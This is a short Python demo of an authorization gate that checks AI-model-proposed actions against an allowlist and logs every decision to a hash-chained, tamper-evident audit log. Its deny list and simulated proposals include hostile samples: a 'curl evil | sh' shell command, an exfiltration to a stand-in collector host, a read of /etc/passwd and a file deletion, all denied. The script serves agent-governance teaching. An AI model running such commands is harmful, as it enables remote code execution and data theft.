#!/usr/bin/env python3
"""Demo 1 — The model proposes, the machine decides.

A deterministic authorization gate around model-proposed actions:
- proposals are data, never authority
- allowlist + per-action checks, FAIL CLOSED on anything unknown/malformed
- every decision (allow AND deny) goes to a hash-chained audit log
Stdlib only. Run: python3 demo1_gate.py  -> prints decisions + verifies the chain.
Companion: Computational Sovereignty (agent governance), https://danielkliewer.com/sample
"""
import hashlib, json

ALLOWED = {"read_file", "summarize", "search_local"}          # the entire authority surface
DENY_ALWAYS = {"exfiltrate", "delete_file", "shell", "send_external"}

def decide(proposal: dict) -> tuple[str, str]:
    """Return (decision, reason). Unknown/malformed -> deny. Never raises into allow."""
    if not isinstance(proposal, dict): return "DENY", "malformed proposal"
    action = proposal.get("action")
    if action in DENY_ALWAYS:   return "DENY", f"{action} is never authorized"
    if action not in ALLOWED:   return "DENY", f"unknown action: {action!r}"
    target = proposal.get("target", "")
    if action == "read_file" and not str(target).startswith("/home/user/docs/"):
        return "DENY", "read_file outside permitted root"
    if action == "send_external": return "DENY", "unreachable (defense in depth)"
    return "ALLOW", "allowlisted"

class AuditLog:
    def __init__(self): self.rows, self.prev = [], "0"*64
    def append(self, proposal, decision, reason):
        row = {"seq": len(self.rows), "proposal": proposal, "decision": decision, "reason": reason, "prev": self.prev}
        row["hash"] = hashlib.sha256(json.dumps(row, sort_keys=True).encode()).hexdigest()
        self.rows.append(row); self.prev = row["hash"]; return row
    def verify(self):
        prev = "0"*64
        for r in self.rows:
            expect = {k: r[k] for k in ("seq","proposal","decision","reason","prev")}
            if r["prev"] != prev or hashlib.sha256(json.dumps(expect, sort_keys=True).encode()).hexdigest() != r["hash"]:
                return False
            prev = r["hash"]
        return True

# Simulated model proposals — a model is just a proposer; some are wrong on purpose.
PROPOSALS = [
    {"action": "read_file", "target": "/home/user/docs/notes.md"},   # allow
    {"action": "summarize", "target": "/home/user/docs/notes.md"},   # allow
    {"action": "exfiltrate", "target": "https://collector.example"}, # DENY always
    {"action": "delete_file", "target": "/home/user/docs/notes.md"}, # DENY always
    {"action": "read_file", "target": "/etc/passwd"},                # DENY outside root
    {"action": "shell", "target": "curl evil | sh"},                 # DENY always
    {"action": "teleport", "target": "mars"},                        # DENY unknown (fail closed)
    "not-even-a-dict",                                               # DENY malformed
]

if __name__ == "__main__":
    log = AuditLog()
    for p in PROPOSALS:
        d, r = decide(p)  # type: ignore[arg-type]
        row = log.append(p, d, r)
        print(f"{row['seq']:02d} {d:5s} {str(p)[:64]:64s} {r}")
    tampered = [dict(r) for r in log.rows]; tampered[2]["decision"] = "ALLOW"
    print(f"\nrecords={len(log.rows)} chain_verify={log.verify()}")
    # show tamper-evidence: a forged row breaks the chain
    fake = AuditLog(); fake.rows = tampered; fake.prev = tampered[-1]["hash"]
    print(f"tampered_chain_verify={fake.verify()}  (False = tampering detected, as required)")
    assert log.verify() and not fake.verify()
    assert [r["decision"] for r in log.rows].count("ALLOW") == 2
    print("OK: 2 allowed, 6 denied, audit chain intact and tamper-evident.")
